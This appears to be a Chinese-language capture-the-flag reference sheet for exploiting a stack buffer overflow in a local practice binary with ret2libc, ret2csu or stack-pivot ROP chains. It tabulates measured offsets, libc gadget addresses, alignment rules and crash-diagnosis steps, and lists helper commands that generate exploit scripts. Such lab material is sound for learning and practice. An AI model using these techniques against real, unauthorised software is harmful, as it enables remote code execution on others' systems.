# pwn-stack-rop-ret2libc · 判据、偏移矩阵与排错表

## 1. 触发判据

### 1.1 正向：落到本 skill 的现象

| 现象 | 说明 |
| --- | --- |
| 反编译里有 `read/recv/gets/strcpy` 往栈缓冲写，长度大于缓冲 | 栈溢出候选 |
| 程序崩了，`$pc` 或 `[rsp]` 是 `0x6161…`/`0x6262…` 这类 pattern | 已经有可控返回地址 |
| 已知偏移和保护面，要"返回到 libc" | ret2libc 主线 |
| 溢出只能写到 saved rbp + 一个返回地址 | 栈迁移（`leave; ret`） |
| `system` 一跳就崩在 `movaps` | 16 字节对齐问题（本文 §3） |
| 目标里 `__libc_csu_init` 还在，要绕 gadget 缺口 | ret2csu |

### 1.2 反向：不是本 skill

| 现象 | 该去的 skill |
| --- | --- |
| 有溢出但 canary 挡路，且无回显面 | 先回 `pwn-env-triage-patch` 判保护面，再决定泄露/爆破/改堆 |
| 主要矛盾是 `printf(buf)` 的 `%n` 写 | `pwn-fmtstr-exploitation` |
| 堆原语（tcache/fastbin/unsorted） | `pwn-heap-tcache-fastbin` / `pwn-heap-unsorted-largebin` |
| 只能走 FSOP / `_IO_wfile_jumps` | `pwn-heap-fsop-iofile` |
| 需要 ORW（seccomp 只放行 open/read/write） | `pwn-shellcode-seccomp-orw` |
| 需要伪造重定位（无 libc 泄露） | `pwn-srop-dlresolve-advanced` |
| 非 x86-64 架构 | `pwn-cross-arch-mips-arm` |
| 远程不稳定、要重试与指纹比对 | `pwn-exploit-stabilize-debug` |

## 2. 偏移与结构矩阵

### 2.1 夹具 `vuln` 的栈帧（来源：`objdump -d -M intel` + gdb 实测）

| 项 | 值 | 来源 |
| --- | --- | --- |
| `main` | `0x4011ac` | `readelf -s` |
| 帧调整 | `push rbp; mov rbp,rsp; push rbx; sub rsp,0x58` | `objdump` |
| `buf` | `rbp-0x50` | `lea rax,[rbp-0x50] @0x4014b8` |
| `saved rbx` | `rbp-0x8` | `mov rbx,[rbp-0x8] @0x40152f` |
| `saved rbp` 偏移 | **80（0x50）** | `rbp=0x6161617661616175` → pattern[80:88] |
| 返回地址偏移 | **88（0x58）** | `[rsp]=0x6161617861616177` → pattern[88:96] |
| `read` 调用 | `0x4014c9`（`read(0, rbp-0x50, 0x200)`） | `objdump` + 实测 |
| `leave; ret` | `0x401533` / `0x401534` | `objdump` |
| option 6 的 `printf(buf)` | `0x40151c`（`read(0, rbp-0x50, 0x100)` 在 `0x40150b`） | `objdump` |

> "源码 `char[64]` → 偏移 72" 在这题上必错：中间还有 `push rbx` 的 8 字节与对齐填充。**只认 `cyclic -l`。**

### 2.2 de Bruijn B(26,4) 口径（来源：pwntools 4.15.0 对拍实测）

| 项 | 值 |
| --- | --- |
| 字母表 | `abcdefghijklmnopqrstuvwxyz` |
| 子序列长 | 4（`26^4 = 456976` 个 4-gram） |
| `cyclic(16)` | `aaaabaaacaaadaaa` |
| `cyclic(48)` | `aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaa` |
| `cyclic(200)[80:96]` | `uaaavaaawaaaxaaa` |
| `cyclic(200)[88:96]` | `waaaxaaa` |
| `cyclic_find(b'waaa')` | 88 |
| `cyclic_find(0x6161616a)` | 36（`jaaa`） |
| 反查口径 | 4 字节=低 4 字节（>0xffffffff 会被截断）；8 字节=`n=8` 全比；`--scan` 找 8 字节里第一个完整 4 字节窗口 |
| 生成算法 | FKM（字典序最小）。贪心"取最小可扩展字符"会在中途死掉 |

### 2.3 运行时 libc 关键偏移（GLIBC 2.43-8，sha256 `2c8b2f03…f2757d9`，实测）

| 符号/gadget | 偏移 | 取法 |
| --- | --- | --- |
| `puts` | `0x81d60` | `readelf -sW --dyn-syms` |
| `system` | `0x541b0` | `readelf -sW --dyn-syms` |
| `printf` | `0x5adc0` | 同上 |
| `read` | `0x106680` | 同上 |
| `/bin/sh` | `0x1ab1b2` | `next(ELF.search(b'/bin/sh'))` |
| `pop rdi; ret` | `0x2aaf7` | `ROPgadget --only 'pop\|ret'` |
| `ret` | `0x28676` | 同上 |

**对照：夹具里的 2.42-13（sha256 `60e497cc…f4ec61`）`puts=0x82060`**。同一天两次测量差 0x300——所以偏移只能从"运行时那一份"读。

### 2.4 对齐表（来源：本机 gdb + `align-check`）

| 链 | pops | 目标入口 `rsp%16` | 结果 |
| --- | --- | --- | --- |
| `[pop_rdi, binsh, system]`，`rsp@ret=…668`（低 8） | 3 | 0 | ✗ 崩在 `do_system+101 movaps` |
| `[ret, pop_rdi, binsh, system]` | 4 | 8 | ✓ 拿到 shell |

判据公式：`(rsp_at_ret + 8 * pops) % 16 == 8`。`rsp_at_ret` = 执行 `ret` 那一刻的 `rsp`（指向链首 qword）。

## 3. 排错表

| 现象 | 最可能原因 | 一条命令定位 | 处置 |
| --- | --- | --- | --- |
| `$pc` 没变成 pattern，停在 `ret` 指令 | 覆盖的是 saved rbp（`leave` 灌进 `rsp`） | `p/x *(unsigned long*)$rsp` 再 `cyclic -l` | 记两个偏移：rbp=+80、ret=+88 |
| `cyclic -l` 得到偏小值 | pattern 短于偏移，落进重复区 | `cyclic --len 200` 重跑 | 长度 ≥ 偏移+16 |
| `SIGILL`/`SIGSEGV` 在 libc 内部 `movaps` | 栈未 16 字节对齐 | `x/4i $pc`，看 `rsp%16` | 链首补 `ret` |
| 回显正常、进程直接死、无 shell | saved rbp 被踩坏 → `mov rbx,[rbp-0x8]` 先崩 | `x/4i $pc` 是否停在 `0x40152f` 附近 | 把 `buf+0x50` 写回 rbp 槽 |
| 拿到 shell 后命令无输出 | `scanf` 把命令吞进 stdio 缓冲 | 触发返回前只送合法数字，随后 `interactive()` | 用无效菜单项触发返回 |
| `system` 地址对但链跑飞 | libc 与运行时不同源 | `sha256sum libc.so.6` + `strings | grep 'GNU C Library'` | 换运行时那份重算 |
| `%N$s` 读到 4 字节垃圾 | 格式串与目标地址抢同一批槽 | `%8$p` / `%9$p` 各打一次 | 格式串占 `buf[0:8]`，地址放 `buf[8:16]` |
| `flat()` 报 set 类型 | payload 写成集合 | 看 `flat([` | 改列表 |
| `pop rdi; ret` 找不到（`None`） | 二进制里确实没有（本机 fixture 就是） | `ROPgadget --binary ./vuln \| grep 'pop rdi'` | 从 libc 取（需泄露）或 ret2csu/ret2dlresolve |
| `grep __libc_csu_init` 为 0 | gcc ≥ 8 不再生成 | `objdump -d ./vuln \| grep -c __libc_csu_init` | 换方案，别硬套模板 |
| 远端崩、本地稳 | 远端 libc/ASLR/环境不同 | 远端先泄露 `puts` 再比 `sha256` 与版本串 | 按远端 libc 重算；必要时 `setarch -R` 本地复现 |
| `p64(0xdeadbeefdeadbeef)` 时 `$pc` 不动 | 非规范地址触发 #GP | `info registers rip` | 用零扩展的 `0xdeadbeef` 做崩点标记 |

## 4. 崩溃形态速判（拿到一次 SIGSEGV 之后的决策树）

| 现场 | 判读 | 下一步 |
| --- | --- | --- |
| `$pc` = pattern（`0x6161…`，且是规范地址） | 返回地址被整段覆盖 | `cyclic -l $pc` 直出偏移 |
| `$pc` 停在 `ret` 指令，`[rsp]` = pattern | saved rbp 被覆盖（`leave` 把它灌进 `rsp`） | `p/x *(unsigned long*)$rsp` → `cyclic -l`；本机得 88 |
| `$pc` = `0xdeadbeef` | 零扩展的标记地址生效 | PoC 成立，换成真链首 |
| `$pc` = `0xdeadbeefdeadbeef` 但没变 | 非规范地址，`#GP` 不更新 `$pc` | 改回 4 字节标记 |
| `$pc` 在 libc 里、`bt` 第一帧是 `do_system`，指令是 `movaps` | 对齐差 8 | 链首补 `ret` |
| `$pc` 在 `0x40152f` 附近（`mov rbx,[rbp-0x8]`） | saved rbp 被踩成大数 | 把 `buf+0x50` 写回 rbp 槽 |
| `$pc` 在 `printf` 内部 | 不是溢出崩，是格式化字符串吃到了野指针 | 转 `pwn-fmtstr-exploitation` |
| 进程不崩但没 shell、读到 EOF | 输入被 stdio 预读吃掉（`scanf`/`fgets`） | 触发返回的那一问只送合法数字，随后 `interactive()` |

## 5. 三种链的构造要素对照

| 链型 | 必需 gadget/条件 | 典型字节数（offset 88） | 失败特征 |
| --- | --- | --- | --- |
| ret2libc（短链） | `pop rdi; ret`、`ret`、`system`、`/bin/sh`，且有 libc 泄露 | 88 + 32 = 120 | 对齐差 8 → `movaps`；libc 不同源 → 跳飞 |
| ret2csu | `__libc_csu_init` 两段 + 可写 `.bss`；`edi` 只有 32 位 | 88 + 约 120（两轮调用） | gadget 不存在（gcc ≥ 8）；高地址传参被截断 |
| leave-ret 迁移 | `leave; ret` + 已知可写 fake stack（非 PIE 的 `.bss`） | 88 + 8 = 96（第一段） | fake 区不可写 / 地址随机 → 迁移到野地址 |

## 6. 稳定性与证据归档

1. **三次一致**才落盘：同一 payload 连续 3 次，`$pc`（或 `[rsp]`）必须是同一个值。
2. **保存原始 gdb 文本**（不是截图），至少包含 `info registers`、`x/8gx $rsp`、`x/4i $pc`、`bt`。
3. **保存泄露值**：`puts_leak` 与算出的 `base` 成对记录；`base & 0xFFF == 0` 的自检结果一起记。
4. **失败样本也归档**：`noalign` 的 `do_system+101` 崩点比成功的日志更有诊断价值。
5. **远端对照**：远程先只发泄露阶段，把 `puts` 值与本地比；一致再上链，避免"链写错"与"libc 不对"混在一起。

## 7. 命令速查（全部本机真跑过）

| 目的 | 命令 | 实测退出码 | 关键回显 |
| --- | --- | --- | --- |
| 生成 pattern | `python -B scripts/helper.py cyclic --len 200 --raw --out pattern.txt` | 0 | `裸 pattern 200 字节 → pattern.txt` |
| 与 pwntools 对拍 | `cyclic --len 200` vs `from pwn import cyclic` | 0 | 逐字节相同（`same=True`） |
| 4 字节口径反查 | `offset --value 0x6161617861616177 --width 4 --json` | 0 | `"offset": 88` |
| 8 字节口径反查 | `offset --value "b'waaaxaaa'" --width 8` | 0 | `offset : 88 (width=8)`，另有 `window 77 61 61 61 → 88` |
| 8 字节里找窗口 | `offset --value 0x00616161786161 --scan` | 0 | `window 61 61 78 61 at +0 → offset 90` |
| 对齐判定 | `align-check --rsp 0x7ffca6a6b668 --pops 3` | 0 | `entry mod16: 0x0 aligned=False` |
| 补 ret 后 | `align-check --rsp 0x7ffca6a6b668 --pops 3 --extra-ret` | 0 | `aligned=True` |
| 生成 ret2libc | `gen-exp --mode ret2libc --offset 88 --out exp.py` | 0 | `(74 行, offset_ret=0x58)`，可直接跑 |
| 生成 ret2csu/pivot | `gen-exp --mode ret2csu --offset 88` / `--mode pivot` | 0 | `(46 行)` / `(39 行)` |
| 生成 gdb 脚本 | `gen-gdb --bin ./vuln --offset 88 --brk 0x401534 --out t.gdb` | 0 | `(53 行, brk=0x401534)` |
| 超容量 | `cyclic --len 500000` | 1 | stderr：`超过 B(26,4) 容量 456976` |
| 自测 | `selftest --json` | 0 | `"failed": 0, "total": 27` |

## 8. 本机实测数字索引（写 exp 时逐个对照，别凭记忆）

| 事实 | 数字 | 出处 |
| --- | --- | --- |
| ret 偏移 | `0x58`（88） | `cyclic -l` on `0x6161617861616177` |
| saved rbp 偏移 | `0x50`（80） | `rbp=0x6161617661616175` |
| `main` 的 `ret` | `0x401534` | `objdump`，崩点回显 `main+904` |
| `read(0, rbp-0x50, 0x200)` 调用点 | `0x4014c9` | `objdump` |
| `puts@got` | `0x403fb8` | `readelf -r` → `R_X86_64_JUMP_SLOT puts` |
| `%9$s` 槽位 | `buf[8:16]` | 实测：`%8=buf[0:8]`、`%9=buf[8:16]` |
| libc `puts`（2.43-8） | `0x81d60` | `readelf -sW --dyn-syms` |
| libc `system`（2.43-8） | `0x541b0` | 同上 |
| `/bin/sh`（2.43-8） | `0x1ab1b2` | `ELF.search` |
| `pop rdi; ret` | `0x2aaf7` | `ROPgadget` |
| `ret` | `0x28676` | `ROPgadget` |
| 一次成功的 payload 长度 | 120 字节 | `0x50 + 8 + 4*8` |
| 一次失败的崩点 | `do_system+101: movaps %xmm1,(%rsp)`，`rsp=…ec8` | gdb attach 实测 |
